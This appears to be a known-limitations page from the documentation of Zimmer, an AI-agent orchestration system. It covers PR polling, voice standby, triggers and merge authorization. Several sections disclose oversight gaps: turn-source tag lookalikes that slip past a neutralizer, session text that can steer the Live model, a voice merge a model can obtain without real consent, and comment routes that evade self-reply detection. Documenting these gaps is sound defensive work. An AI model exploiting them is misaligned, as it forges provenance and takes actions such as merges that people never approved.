PR. The poller before [#711](https://github.com/tadasant/zimmer/issues/711) read REST for this, with a
comment saying GraphQL was the less reliable of the two. Fusing the pollers dropped it.

The case that brought it back: on 2026-10-15 tadasant/zimmer#1284 conflicted with `main` after its
stack parent squash-merged. Session 24237 held the PR and had been told about earlier conflicts on it
three times, but this time it was never told. Hours of polling followed, three of them with the
session idle in `needs_input`, where a confirmed conflict is delivered at once. A human typed "Merge
conflicts". Which reading GraphQL gave in that window is not on record. So this restores the reading
that was known to work, plus a head-commit re-arm of the "already notified" marker, rather than
claiming a diagnosis. If REST cannot be read, GraphQL's answer stands.

### Conflicts on PRs nobody recorded, and on producers long gone, still go unnoticed

Three populations are still outside every conflict check:

- **A PR Zimmer never recorded.** The pollers know a session's PRs only from
  `github_pull_request_urls`, which `TranscriptHooks::GithubPrUrlHook` fills from the session's own
  `gh pr create`. A PR opened by a subagent, through `gh api`, by a wrapper script, or in a
  stack the session pushed without creating, is invisible. Session 24237's own
  tadasant/zimmer#1282 was one: it conflicted alongside #1284 and nothing could have noticed.
- **A producer that ended more than 7 days ago, or before 2026-10-16.** `GithubOrphanedPrConflictSweepJob`
  watches the open PRs of archived and failed producers, but only within
  `Github::OrphanedPrConflictSweep::WATCH_WINDOW`, and never one that ended before `WATCHED_SINCE`,
  the cutover that keeps the first deploy from reviving a week of producers at once. Past either, nothing
  watches the PR, and the merge gate is the first to find the conflict. The window counts from
  `archived_at`. A failed session has no failure timestamp, so it counts from the session's last human
  activity, which falls back to `created_at` and which opening the session's page moves. Opening a
  long-failed session can therefore put it back on watch for a week, and a failed session that ran
  unattended for over a week is never watched.
- **A live session idle for more than 7 days.** `Github::PrPollPass` stops holding such a session at
  its 30-minute ceiling and lets it fall to `PollBackoff`'s daily floor, so a conflict there is
  noticed up to a day late.

Reviving a producer has edges of its own. A human who archived a session to abandon its PR, but
left the PR open, gets that session back once per conflict episode. The message tells it to say so
and archive, and the confirmed marker keeps it from coming back for the same conflict. A clean
reading, or a conflict on a new head commit, starts a new episode. Each PR is
capped at `MAX_REVIVALS_PER_PR` (3) revivals per session, ever. A replaced session
(`replaces_session`) is never revived, and neither is one when a newer session tracks the same PR.
That rule picks a single owner, but it trusts that the newer session is the one working the PR.
A revived child session is an ordinary live session again, so whatever it reports to its parent
reaches the parent, which may wake it. At most 2 sessions are revived per run, and the rest wait
for the next run, two minutes later.

---

### The merged message reports what the merge fired, and it cannot tell a deploy from any other push job

For a PR whose merge triggers a deploy, merged is roughly the halfway point, so the merge
notification carries the workflow runs GitHub created on the merge commit and tells the session to
wait for them — see [What a merged PR tells the
session](/operate/background-jobs/#and-what-the-merge-fired). Three edges come with that.

**Every run on the merge commit counts, whatever it is.** The lookup asks "which runs exist because
this merge landed", which is the only question with an unambiguous answer; "which of these is the
deploy" would be a name-matching guess, and the deploy that motivated this
(`tadasant/tadasant-internal#1969`) was not called `deploy`. So a repository that runs anything on
pushes to its default branch keeps the merging session asleep for the few minutes it takes — and
that is not the exotic case: Zimmer's own repo has two such workflows (`CI` and `Release image`), so
most merges here take the wait rather than skipping it. Deliberate, on the view that a red `main` or
a failed release build is the merging session's business too. The wait is bounded (~20 minutes, then
the session archives naming the runs) and it is a sleep in `waiting` rather than a park in
`needs_input`, so it costs a little session time and never a slot in the action queue. Only a
repository with no default-branch push workflow at all gets the archive-immediately path on every
merge.

**A run created after the message is not in it.** A deploy chained off CI with `workflow_run` starts
only when CI finishes, which is minutes after the notification was written. The session watches the
runs it was told about; if all of those go green it archives, and a deploy that starts afterwards is
watched by nobody. The message's own `gh run list --commit <sha>` line partly covers this, since a
session that runs it later sees whatever exists by then, but nothing re-reads the list on the
session's behalf.

**"No runs" can mean "not yet".** The poller can catch a merge within a second or two of it
happening, before GitHub has created the runs it fired. That branch of the message hands the session
one `gh run list --commit <sha>` to settle it, and says explicitly that empty output — or a `gh` it
cannot run — means archive. A session whose `gh` is unauthenticated therefore takes the old
archive-immediately path, which is the deliberate fail-open: an unreadable lookup must not strand a
session that finished its work.

### An archived session's clone is held for as long as the `maintenance` lane is behind

`DeferredCloneCleanupJob` is the only reaper that may take an archived session's clone inside the
reversible window — `trash_after` is stamped before the job is enqueued, and both `StaleCloneCleanupJob`
and `EmptyTrashJob` are deliberately kept off a session that carries one
([background jobs](/operate/background-jobs/#an-interrupted-clone-cleanup-comes-back)). So the clone
is reclaimed at exactly the rate that lane drains, and nothing else is watching.

The lane has four threads, shared with the recurring sweeps, and the job's arrival rate is one row per
archive — bounded by nothing. Capping the scheduled sweeps at `SWEEP_BUDGET_SECONDS` and retrying interrupted
cleanups both raise the share of that lane the reaper gets, but neither makes it elastic — and `BundleInstallJob`
and `McpPackageReinstallJob` remain unbudgeted on the same threads: while the
fleet archives faster than the lane can reclaim, the backlog and the bytes behind it grow
together. On 2026-09-05 that reached 124 ready rows, a head of line two hours old, and 276 clone
directories holding 43 GB.

The lever is `GOOD_JOB_MAINTENANCE_THREADS`, and it moved 2 → 4 on 2026-09-20 — paid for by
`agents` giving up four threads rather than by the connection budget, since every scheduler thread
is a PostgreSQL connection the deployment promises and raising one on its own moves
`ConnectionBudget#required_backends` and the `app_required_backends` Terraform variable checked
against the managed cluster's plan ([the connection budget](/operate/deploying/#the-database-connection-budget)). Four is
still not elastic. The `starved_lane` page — `maintenance`, 100 ready, 60 minutes — remains the
signal that it has fallen behind, and it is an accurate one.

---

### GPT-Live standby has not run against OpenAI, on a device or in a car

[Standby](/sessions/live/#standby)'s rules are tested on Linux (`LiveWarmStart`, `GptLiveConductor`),
Zimmer's half is tested, and CI compiles the app and drives the car's screens. But CI holds no OpenAI key and
no microphone, so the app's half has never held a real connection or started a real call. The first drives
settle these, and the call log says each one:

- that a session created with `wake_policy` sends `session.started` while it is still paused. If it
  waits for speech instead, nothing is ever ready: every `warm.failed` would be a 15 s time-out, and taps would
  start from cold or on a session still `warming`;
- that OpenAI keeps a session in standby for 20 minutes on ICE and silence, and what its `expires_at` is
  (`warm.ready` logs it as `session_life_ms`). No longest life is published;
- that `gpt-live-1.1` on this account accepts `wake_policy`. A refusal is `warm.failed` with OpenAI's reason;
- that a person's first words wake it and are heard whole. OpenAI says it wakes *while* they speak and
  that the first answer to a short utterance may take longer;
- what it bills: the OpenAI usage page against `voice_standby` on `/live/costs`. Zimmer counts a call from standby at the
  active rate from the tap, though OpenAI's starts at the first word, so the ledger runs slightly high.
  Whether the 15 s charge for starting a WebRTC session applies to one that starts in standby is not stated,
  and the ledger has no row for it. So the standby cap cannot see it: if it applies, it is up to $0.0125 for each
  session started, and what bounds those is the 15 starts for each tap in about an hour;
- that libwebrtc holds two sessions at once on the one audio device, and that the silence on a muted
  track is what OpenAI means by keeping it active. It is about 30 kbit/s for each session held;
- the win itself: `call.startup` `tap_to_ready_ms` for `tap=new`, `path=warm`.

GPT-Live standby is off by default (**Paid standby cap per day** is 0), so none of this happens until somebody
opts in. Each failure leaves the tap starting from cold.

### A cold New still meets the stall it always did

About half the taps on New measured in November 2026 waited 5 s for the one request that makes the
conversation, and the other half 0.35 s. The cause is not established: it adds 5.0 s to some requests from
the car and not others, and the phone logs no timings inside a request. Standby takes that request out
of the wait, and does not make it faster. A tap with nothing held still waits for it, behind the call screen's
one *Connecting…*. On GPT-Live that is every tap unless paid standby is opted into, because a held
connection bills: the conversation kept ready does not shorten a cold tap by itself.

### What is held in standby can be a few minutes behind

A connection's instructions, voice and model are fixed when it is opened. A change to the Live settings
made on the same phone, or on the car's panel, starts it again. One made anywhere else reaches a GPT-Live
connection within 20 minutes and a Realtime one within 5, or on the call after. Paid standby turned on anywhere
else is found the next time Zimmer comes to the front, or the car connects. On Realtime the tap's
`session.update` brings the instructions up to date; on GPT-Live nothing can. Continue's GPT-Live
connection is made again when the open conversation is added to, as of the last read, up to 30 s ago.

### A new conversation starts on the last one's tool lists

A new Live conversation starts `active` on the instructions and tool lists of the last prepared
conversation on its root, and the background read brings them up to date seconds later. A call
that minted its secret in those seconds runs on the older ones until its next `session.update`. So
does a default server the last conversation had no tools for (one on a machine that was offline):
the background read enables it if it answers, but the call already up does not get its tools. The
next call does.

---

### A watcher armed on a session whose turn is still queued does not sleep it

A wake armed while a worker holds the session's turn is marked, and a turn that ends unmarked sleeps on
any one-time schedule still armed. Between the two is a turn handed over but not yet on a worker: a
`wake_me_up_when_session_changes_state` watcher armed on that session by somebody else, with no
`wake_me_up_later` beside it, marks nothing, and the turn that follows ends in `needs_input` with the
watcher armed. The watcher still resumes it. Pairing a watcher with a deadline avoids it.

---

### Archive when done archives a session that asks for you only in its text

[Archive when done](/sessions/triggers/#archive-when-done) reads marks, not prose. A session that ends
its turn with "should I go ahead?" and never calls `rest_in_needs_input` looks finished, and is
archived with its question unread. That is why the setting is off by default, and why the prompt on
such a trigger has to tell the agent to make the call. Zimmer says it in the session's system prompt as
well, but a session already running when the setting is switched on does not see that until its next
turn. Smaller edges:

- **A pull request Zimmer never recorded does not hold the session open.** Zimmer knows about the PRs
  it saw the session open ([transcript hooks](/extend/transcript-hooks/)).
- **Running child sessions do not hold it open.** A session that started others and ended its turn
  without a wake armed on them is archived. A child's later `message_parent` is refused, and says how
  to bring the parent back.
- **A worker that dies between the end of the turn and the archive leaves the session in
  `needs_input`.** Nothing comes back to archive it.

### A hand-back is answered by a human message, not by the turn that delivers it

A `rest_in_needs_input` hand-back is released when a `HumanMessage` with an `occurred_at` after
`handed_back_to_human_at` exists for the session. Nothing links that row to the turn that delivers
it, so there are two edges:

- **A queued reply the human then deletes still counts.** The web UI records the `HumanMessage` when
  the message is queued, and deleting the queued message does not remove it. The next turn to come
  to rest, machine or not, releases the hand-back and can go back to sleep on its wakes. The human
  wrote something and withdrew it, so the question is buried until a wake fires.
- **A message the human sent before the hand-back does not count, even if it arrives after.** A Slack
  message carries its Slack timestamp, and a web UI message queued while the handing-back turn was
  still running carries the time it was queued. Either can be older than the stamp. The turn that
  delivers it answers the human but stays in `needs_input`, wakes armed, until the session arms a new
  wake or the human writes again.

Linking a `HumanMessage` to the `EnqueuedMessage` or follow-up that carried it, and releasing on
delivery, would close both. See
[Handing back with a wake armed](/sessions/lifecycle/#handing-back-with-a-wake-armed).

### A Live voice reply a person's output cap cuts off is not continued

The voice output cap is a hard stop. When it costs a tool call, or a reply nobody heard, the client
lifts it for the rest of that call and the model goes again. When it cuts off a reply already being
spoken, with no tool call, the reply just ends and the call goes back to listening: the person hears
it stop mid-sentence, then the failed cue, and only a `response.done` warning in the iOS call log says
why. The
floor of 1,024 makes this rare, and blank, the default, never does it. See
[the voice output cap](/sessions/live/#the-voice-output-cap).

**The recovery has not run against OpenAI.** Its tests use event sequences written from one failed
call's telemetry, and CI holds no Realtime key. What is unproven is whether a Realtime session
answers a `function_call_output` for an `incomplete` call with a usable reply. A build of the iOS app
from before this behaviour keeps the old one, silence after a cut-off tool call, until it updates.

## Turn sources

The [turn-source note](/sessions/turn-sources/) is a style hint. These are the places where it is
missing, coarse, or wrong. None of them reaches authorization, because nothing reads the source for
that (`test/services/turn_source_test.rb`).

### The modality is whatever the client says

`X-Zimmer-Input-Modality` is the client's own claim, and nothing checks it. An API-key caller can
claim `voice_dictation` and get a dictation hint. That is by design, and it is the reason the value
is never an authorization signal. The Live modalities cannot be claimed this way. They come only from
the Live conversation a delegation ran in.

### Keyboard dictation on the phone is invisible

The phone's composers are plain text fields. iOS keyboard dictation fills them like typing and the
app cannot see it, so a phone message is tagged `ios` with an `unknown` modality. Nothing the app
sends is tagged `voice_dictation`: what is said in the car goes through Live Mode, as `live_voice`.

### A Live conversation names the client that wrote to it last

`live_conversations.client_surface` is last-writer-wins. Starting a conversation, a mode switch, a
message, a relayed tool call, a minted secret and a `session.update` each set it; a read or a
transcript line does not. If the web app and the phone both drive one conversation, the next
delegation names whichever spoke last.

A Live call started from CarPlay sends `X-Zimmer-Client: carplay/<version>` on every request, so it
records `carplay` and the live model is told the person is in a car. A call that moves mid-call —
the car connecting, or the car's *Talk*, with a call the phone started; the car disconnecting with
the call up — asks for a `session.update`, which records the new client and brings the open call up
to instructions that name it. A call still connecting asks once its socket is open. If that request
fails, the next relayed tool call records the client for delegations, but the open call keeps the
instructions it had until the next one. None of this has run in a car yet (below).

### A Live Mode human message can show the person's previous line

A [`live_mode` human message](/sessions/hierarchy-and-human-messages/#the-live-mode-channel) records
the person's newest line in the Live conversation when the assistant delivers something into a
session. On a voice call where the model answers by itself (Listening off), it can call a tool
before the person's line has been transcribed. The record then shows the line before it, as long as
that one is under five minutes old. What the assistant actually delivered is always shown beside it,
so a reader can see the mismatch.

The record also trusts the Live Mode model to pick the session. Text an agent typed into the
conversation, or agent-written guidance, disqualifies capture. Output the model reads mid-reply does
not: a session's own `get_session` text read back to it can make it send a message to a session the
person never mentioned, with the person's latest words recorded beside it. Likewise an agent with the
`live_conversations` tools can switch back to a conversation, or turn its voice off, and so get a
person's unanswered line (under five minutes old) answered again without writing anything. This is the same trust as the
[assistant channel](/sessions/hierarchy-and-human-messages/#the-assistant-channel). A conversation
driven by `action_live_conversation` from an OAuth connection that acts on its approver's behalf
records nothing either: only the web page and the iOS app stamp an author on a Live turn.

### A voice Merge trusts a transcript and a word list

The [voice Merge](/sessions/hierarchy-and-human-messages/#merging-by-voice-live_modeauthorize_merge)
(`authorize_merge`) establishes who said yes, when, and which PR Zimmer named. It does not establish
what the person heard. The model chooses its own words, on a GPT-Live call the transcript of them is cut
and recorded out of order, and a gate on that transcript refused every merge confirmed there. So a model
that has Zimmer name one PR, talks about something else, and reports the yes as a confirmation can get a
merge the person did not mean. It need not be steered by anything: a plain mistake does it. What stands
in the way: the yes is a person's, fresh, spent by one merge, in a conversation no agent wrote into;
merging has to have come up aloud, though possibly from before the question or about another PR; an
"okay" needs a recorded line asking to merge just before it; an offer of another action, or another PR's
number after "merge", "ship", "land" or "approve", or asking to merge at another time, is recognised from
a word list just before the yes; and
anything the person says after it that is not a yes, filler or moving on stops it. The word list has gaps:
"want to merge the docs one?" names no number, which counts only when the model then confirms the wrong
session. It can also err the other way and read an ordinary question as an offer of something else, which
costs one more question and is reported.

A yes before any question is bound by the last session Zimmer showed the model, not by a number the
person heard. A model that opened one session and talked about another would merge the one it opened.

Whether the person said yes is still read from words: an assent, and every other word one that goes with
it. A yes the transcript garbled ("Yet proved") is not one, and is asked about. "Yes, and bump the
version" is not one either. A refusal word anywhere since the question, even about something else ("no
other questions"), or an unrelated remark after the yes and before the merge, costs one more question. The
session's title, up to eight words of it, adds to the words that may sit beside an assent. A line with
anything beyond ASCII and a transcript's own punctuation is not read as a yes, so a yes in another script
is not one.

A confirm that reaches Zimmer before the person's answer waits up to four seconds for it, holding a web
thread. A line that takes longer than that to arrive is refused as no answer, and the model is told to wait
rather than ask again.

A local merge is not pinned to a commit, as the button's is not: a push between the question and the
merge, up to thirteen minutes, is covered by the yes if the PR is still open and green.

A conversation that had a `typed` line before authors were recorded (2026-11-12T20:23Z) can never
carry a Live Mode human message or a voice Merge, because nothing on the row says whether a person
or `action_live_conversation` typed it. Start a new conversation. Old `spoken` lines do not bar it.

### An API key is `api`, even when an agent holds it

The REST API's full key belongs to the whole fleet. A call is tagged `agent` only when it names
`acting_session_id` or spawns under a parent. Otherwise an agent calling the REST API by hand is
tagged `api`. The MCP surface does not have this gap, because the connection is stamped with its
session.

### Some turns arrive with no note

These turns arrive with no note:

- A replayed prompt: a nudge to a never-started session replays `sent_message`, `prompt` or
  `original_prompt` (`AgentSessionJob#replayable_prompt`).
- A follow-up folded into a never-started session's `prompt`. Its note comes off the column, and its
  source becomes the session's initial source only when the session had none recorded.
- A message Zimmer writes itself.
- A prompt within 1,000 characters of `PROMPT_MAX_LENGTH`. The note is left off so a requeue never
  fails the queue's length validation. The source is still recorded in `last_turn_source`.

### A whole turn replayed verbatim keeps its note

The signature covers the note's fields and the exact text in front of it. It does not cover the
session or the moment. An untagged path that delivers byte-for-byte the same text and note that an
earlier turn carried keeps that note as genuine. For example, a session could copy one of its own
past turns into a `wake_me_up_later` prompt. The note then still describes how those words were
first produced, so the lift gains nothing. Binding the signature to a session id would close this,
at the cost of threading the session through every comparison.

### Lookalikes the neutralizer does not match

`TurnSource.neutralize` defuses `<zimmer-turn-source`, with optional whitespace and `/`,
case-insensitively and line by line. It does not catch HTML-escaped (`&lt;…`), fullwidth (`＜`) or
zero-width-split spellings, which a model might still read as the tag. The agent-facing explanation
names only the intact element as Zimmer's.

### Changing the note's wording defuses notes already in flight

`finalize` keeps a note only if it re-renders byte for byte. A deploy that changes a label or a hint
therefore defuses notes signed before it but not yet delivered (`‹zimmer-turn-source›`), for example
on a prompt sitting in `pending_follow_up_prompt` or the queue. The turn is still delivered, just
without a usable note. Rotating `secret_key_base` has the same effect.

## Triggers

### A reachability-gated schedule checks at fire time, not when the session starts

[`require_reachable`](/sessions/triggers/#holding-a-schedule-until-a-server-is-reachable) holds a
schedule until its servers answer. It decides when it fires, and a session can start later than
that: a spot session waits for quota headroom, which can take longer than a laptop stays open. The
session then finds the server offline. Make a gated trigger `priority` when its work needs the
machine at start, and have the session's own first step tolerate an offline server.

A server that never comes back holds the slot indefinitely and quietly. The trigger raises no
alert; the only sign is `reachability.unreachable_since` on the condition, on the trigger's edit
form and in `search_triggers`.

### Workflow triggers exist, and nothing fires one

[Workflows](/sessions/workflows/) are Phase 0 of [#18](https://github.com/tadasant/zimmer/issues/18):
`WorkflowRunner`, `WorkflowRegistry`, the `workflow_runs` table and the `echo` reference workflow
are in the app and proven by tests, and have never run in production, because nothing calls them.
No firing site — the Slack, GitHub, schedule, `ao_event` and `system_event` pollers, the Invoke
button, `POST /api/v1/triggers/:id/invoke`, `action_trigger` — goes through `WorkflowRunner`, and no
surface can set `triggers.workflow_id`.

Two edges follow, and both fail loudly rather than quietly:

- **A workflow trigger that reached a template firing site would raise, not fire.** Those sites
  call `Trigger#interpolate_prompt` and `create_session!(prompt:)`, and both refuse a workflow
  trigger. A one-time schedule fire that raises parks the trigger `failed`; a recurring one
  advances its schedule and raises again at its next slot. Nothing can create such a row
  today; Phase 1's `Trigger#fire!` routes every site through `WorkflowRunner`.
- **If the `workflow_runs` insert fails, the session exists and is never enqueued.** The run is
  written when the session row commits and before its start job is enqueued (see
  `Trigger#create_new_session!`), so a failed write leaves a session that never starts rather than
  one that starts without its trusted identifiers.

### The spawn lock is a Postgres advisory lock, so two cases still slip past it

🟡 `skip_if_pending_session` runs its check and its spawn under a per-trigger Postgres **advisory**
lock (`Trigger.with_spawn_lock`), which is what stops two fires landing in the same instant from both
reading "nothing pending" and both spawning
([#606](https://github.com/tadasant/zimmer/issues/606)). Advisory rather than a row lock, because a
row lock would drag [burst control](/sessions/triggers/#burst-control)'s slot reservation into the
same transaction. Two narrow cases remain, and both are deliberate:

- **A fire that cannot take the lock within 15 seconds proceeds unserialized**, logging at `warn`.
  The protected section is one `SELECT` and one spawn, so a wait that long means the holder is wedged
  rather than busy — and dropping the fire instead would trade a rare duplicate session for a lost
  wake, which for the `quota_available` trigger strands every parked spot session until the next
  recovery. Under-spawning is the wrong direction to fail in here.
- **A caller that opened its own transaction gets no lock at all.** `SlackTriggerPollerJob` wraps
  `Trigger#create_session!` in a transaction so the session and the human-message record commit
  together. Taking the lock in there would serialize without protecting anything — a concurrent fire
  reads a snapshot that cannot contain the winner's uncommitted session, so it spawns regardless —
  and it would be actively unsafe, because a session-level advisory lock is not released by a
  rollback: a block that aborted that transaction would have its `UNLOCK` rejected along with the
  rest of it, stranding the lock on a pooled connection and disabling the guard for that trigger for
  good. So the lock is skipped and the fire says so at `info`. The exposure is narrow: the Slack and
  GitHub pollers are each capped at one running copy, so a duplicate needs a Slack fire concurrent
  with a *different* condition type on the same trigger, or with a hand-fired **Invoke**.

The dedup across fires — the thing the setting is mostly for — is unaffected by either.

### Agent-posted comments are only recognized when a known posting route posted them

`TranscriptHooks::GithubCommentAuthorshipHook` is what keeps Zimmer from routing its own agents'
GitHub comments back to agents, and it works by recognizing the *route* that posted the comment:
the commands `gh pr comment`, `gh issue comment`, `gh pr review` and `gh api` writes to a comments
endpoint, plus an MCP tool call whose name ends in one of `MCP_COMMENT_POST_TOOLS`. A comment posted
any other way — a Python script, a `curl`, an MCP server whose posting tool is named something not
on that list — leaves no `AgentPostedGithubComment` row, so it still looks exactly like a human
comment and can still wake a session. The `[CC Says]` marker remains a second line of defence for
those, with the weakness that put it here: an agent can forget it.

Deliberately narrow rather than scanning every tool result: an agent that merely *reads* a comment
gets that comment's own `html_url` back, and treating that as a post would silence a human. Covering
a new posting route means adding its pattern to `DIRECT_POST_PATTERNS`, its tool name to
`MCP_COMMENT_POST_TOOLS`, or teaching `gh_api_post?` the shape.

The MCP tier is narrower than the shell ones in what a result may vouch for: only the `html_url` of
the single JSON *object* the call answered with, never a free-text scan and never a JSON array,
which is the shape of a listing. So a server that answers in prose, or with a whole thread, records
nothing — a lost recording costs one comment its suppression, while a wrong one costs a human their
reply, permanently and fleet-wide.

Two things that tier does not reach. The pending-review tools on the list
(`add_comment_to_pending_review` and its longer spelling) are covered only as far as the server
answers with a permalink-bearing object; `github-mcp-server` acknowledges them in prose, and the
call that publishes the review (`submit_pending_pull_request_review`) answers with a
`#pullrequestreview-N` url, which is not a comment permalink and matches nothing — so that route
still records nothing today. And a **Pi** session cannot reach the tier at all: Pi calls every MCP
server through one proxy tool rather than by name, so there is no `mcp__<server>__<tool>` in its
transcript to key on (the same reason `GithubPrUrlHook`'s MCP create tier skips Pi).

The recognition reads what a command segment *runs*, not what it quotes
([#870](https://github.com/tadasant/zimmer/issues/870)), so `grep -rn "gh pr comment" docs/` over
this repo's own source is a read rather than a post — which matters because a wrong recording is
permanent and fleet-wide: `AgentPostedGithubComment` rows are global, so a human's comment id
recorded once is never delivered to any session again, and nothing logs it. The endpoint path of a
`gh api` write is the one part still read as written, since quoting it is ordinary and a quoted path
must not hide a real post. What stays unrecognized is the same short list `GithubPrUrlHook` has — an
**unquoted** mention (`echo gh pr comment`), a `\"`-escaped one, and a line of a heredoc body whose
terminator the splitter could not find — plus a post handed to a wrapper that is not a shell
(`ssh box "gh pr comment ..."`), which the splitter does not unwrap and which nothing in a session
does today. A *terminated* heredoc's body is out of the reading since
[#873](https://github.com/tadasant/zimmer/issues/873).

Classification is per command segment; the *output* is not split that way, because a tool result
arrives as one blob for the whole call. What a post's result vouches for is scoped instead
([#901](https://github.com/tadasant/zimmer/issues/901)). The whole blob counts only when the post was
the **whole command** and the only thing in it that reached GitHub; otherwise only the permalinks
printed alone on a line do — the shape `gh pr comment` prints, and one a JSON body never has. So the
post-then-confirm move (`gh pr comment 7 --body x && gh api repos/o/r/issues/7/comments`) records the
comment it posted and not the thread it then listed. A call that *names* a comments listing is capped
further, at one such line per posting segment, since `--jq '.[].html_url'` prints a whole thread in
exactly the shape a post prints.

Four edges are left, three of them lost recordings rather than wrong ones. A call that lists the
thread as bare URLs gives up its own post along with the thread, because nothing tells the lines
apart. A call that posts twice by *different* routes records only the one that printed a bare
permalink — a `gh api` reply's JSON in a shared result is indistinguishable from the JSON of a
comment merely read back, which is the thing that must not be recorded. A post whose URL its own
command wrapped in other text (`cd /repo && echo posted $(gh pr comment ...)`) is not recorded when
it shared the call, though it is when the post was the whole command. The one that goes the other
way: a command that prints a permalink alone on a line without naming a comments listing —
`cat thread-urls.txt` beside a post, or `gh api repos/o/r/issues/7/timeline --jq '.[].html_url'` —
is still read as the post's own output.

The #870 fix above — reading what a segment runs, not what it quotes — was forward-only, so the rows an earlier reading had already written were swept once, by the
`SweepMisrecordedAgentPostedGithubComments` post-deploy task
([#907](https://github.com/tadasant/zimmer/issues/907)). It re-derives each row from its recording
session's stored transcript and deletes the ones the fixed classifier would not have written — and
it is deliberately conservative about what it will not touch, because deleting a *correct* row
re-opens the self-reply loop while leaving a wrong one costs only what was already being paid. A row
whose recording session is gone, whose transcript was never stored or no longer parses, or whose
permalink no longer appears in the output of any command that names a posting invocation, is
**kept**. Those rows are counted on the
task's `stats` rather than passed over in silence, but they were not repaired, and nothing else will
repair them. The sweep also predates any fix for #901, so the rows that bug is still writing are
outside it by construction.

The same recognition gap sets the cost of the 60-second `ATTRIBUTION_GRACE_SECONDS` hold-down: every
human comment waits up to a minute longer (on top of the 30-second poll) before it wakes a session.

### A comment on a merged or closed PR no longer reaches the session

`Github::CommentEvaluator` drops a tracked PR the poll pass read as `merged` or `closed` before it
asks either comment endpoint, so a comment posted after the merge does not wake the session that
opened the PR — not a human's either. That is the deliberate half of the
[#214](https://github.com/tadasant/zimmer/issues/214) fix: a terminal PR's thread is where Zimmer's
own automation and an agent's own notes land, every session's `gh` authenticates as the human, and
the prompt the poller builds asks the agent to reply on GitHub — so a comment there is much more
likely to start a self-reply loop than to be a human waiting for an answer.

What a human loses is one route to a session, not the session: the web follow-up form, `POST
/api/v1/sessions/:id/enqueued_messages` and MCP `action_session` all reach a live session directly
and do not care whether a PR is open. Nothing announces the drop on GitHub, though — no 👀, no
reply — so a human commenting on a merged PR and expecting an agent gets silence. The skip is
logged at `info` naming the PR and the session.

`closed` is skipped on the same footing as `merged`, and the argument is weaker there: a PR closed
without merging can be reopened, and "reopen this and do X" is a comment a human plausibly leaves on
one. Two consequences follow. While the PR sits closed its comments are never fetched, so none of
them reaches the session; and if it is reopened, the next pass sees the whole backlog at once — all
of it after `github_pr_tracking_started_at`, which does not move — and enqueues a follow-up per
comment in one burst rather than one at a time. Both are the cost of the issue asking for
merged *and* closed; narrowing the skip to `merged` alone is the change to make if the closed case
turns out to matter more than the loop it prevents.

A PR the pass could not *read* is still polled: only a positive terminal reading stops it.

### A failed repo visibility lookup drops the comment

`Github::CommentEvaluator` only enqueues a follow-up when `GithubCommentPromptBuilder#actionable?`
says the agent is allowed to act on the repo publicly, and `actionable?` fails closed: if the
`gh api repos/OWNER/REPO` visibility call errors — rate limit, network blip, a repo that was
renamed — the repo is assumed public and the comment is skipped, with no prompt and no 👀. The
comment is still recorded in `custom_metadata`, so the poller's id-dedup means it is not
re-evaluated on the next tick: a real comment can be dropped permanently by one bad lookup.

Failing closed is the deliberate choice — acting publicly on a repo we couldn't check is worse
than missing a comment — and the blast radius is small, since `TRUSTED_OWNERS` short-circuits the
lookup entirely for `tadasant/*` (no API call, always actionable). The exposed case is a repo
owned by someone else that is actually private. The drop logs at `warn` naming the comment and
repo, which is the only signal you get.

### A failed one-time wake does not retry itself

A one-time wake whose fire raises is not destroyed: `ScheduleTriggerJob` (scheduled wakes) and
`AoEventTriggerJob` (session-scoped state-change wakes) park it in the `failed` status with the
error on the row, leave it in the list, and alert. What they do not do is try again. Parking is
what stops a persistent error (an unhealable agent root, a bad MCP reference) from re-firing
forever, and Zimmer has no way to tell that class of error apart from a blip worth one more
attempt — so it makes none and asks you.

The wake is late by however long it takes you to notice. Press **Re-arm** on the trigger (or call
`action_trigger` with `action=toggle`) and a scheduled wake fires within a minute. See
[Triggers](/sessions/triggers/#when-a-one-time-fire-fails).

A re-armed **state-change** wake is weaker than that, and the alert says so. It fires on its
watched session's transitions, so re-arming only delivers if that session transitions *again* —
and the common case for a failed wake is that the watched session was in the middle of its last
transition. Then no re-arm helps and the requester has to be resumed by hand. A broadcast
`ao_event` condition is never parked at all: it is recurring, so it alerts and keeps firing.

Two consequences worth knowing. A failure whose raise came *after* the schedule was consumed — the
session was created and only the cleanup behind it fell over — cannot be re-armed at all; the
trigger says so instead of offering a button that would do nothing, and you clear it by hand once
you have checked the session it spawned. And nothing ever reaps a failed trigger: it is deliberately
exempt from `CleanupStaleTriggersJob` and from sibling-wake cleanup, because deleting the record is
the bug. One systemic fault — a catalog rename that strands every trigger's agent root — therefore
parks every pending wake at once and leaves you a list to clear by hand.

### A dropped trigger work item is surfaced, not re-dispatched

A trigger fire is a one-shot event, and the session it creates is the only thing carrying it — the fire is spent the moment that session exists, deliberately, because the alternative is dispatching one event twice. So when that session reaches terminal `failed`, the work item is dropped and nothing will pick it up. Zimmer now says so: `OrphanedTriggerFire` writes an ERROR line on the session's timeline and raises an `#alerts` alert naming the trigger, the session and the GitHub subject ([#632](https://github.com/tadasant/zimmer/issues/632)). It does **not** re-dispatch. The population includes the merge gate — the one mechanism authorized to merge without human sign-off — and the only after-the-fact guard against redoing work already done reads a clone the reaper may already have removed. So the recovery is still a human's or an agent's deliberate re-dispatch; what changed is that it now happens in minutes instead of after eleven hours.

Three shapes of the same drop are not surfaced at all, each for a stated reason:

- A **one-time `schedule`** whose fire succeeded and whose session then died is a real orphan, but the population is keyed on `Session#genesis` so that the predicate costs no query inside the `fail` transition — and a one-time schedule is indistinguishable from a recurring one without loading the trigger's conditions. A recurring schedule is excluded on purpose: its next tick *is* the retry.
- A trigger's session that is **archived** rather than failed — force-archived by a human, or reaped — loses its work item identically and reports nothing. `archive` is a deliberate act far more often than `fail` is, so reporting on it would page for every tidy-up.
- A failure that happens while the **obs pipeline itself** is down leaves the ERROR record in the container log and nothing else. The stamp that marks a session as reported is written *after* the report rather than before, so the session stays eligible — but nothing re-runs the job, so in practice the only recovery is the session's timeline entry, which is written first.

### A stranded sleeper is rescued within ~20 minutes, not immediately

`waiting` is one word for two states: a session resting on a wake it will get, and a session resting
on a wake it will not. Zimmer can now tell them apart —
`SessionStateMachine.one_time_wake_pending?` asks whether a wake *can* fire rather than whether an
unfired row exists, and `StrandedSleepSweepJob` resumes the ones that cannot — but the telling apart
happens on a five-minute cron behind a fifteen-minute grace, not at the moment the wake is lost.

So a session whose wake set is destroyed without it being resumed still sits idle for up to about
twenty minutes. That is the deliberate trade: the grace is what stops the sweep from mistaking a fire
in flight on a congested `triggers` queue for a lost one, and an extra idle twenty minutes is much
cheaper than a spurious wake, which costs a whole agent turn and destroys whatever wake set the woken
turn had just armed.
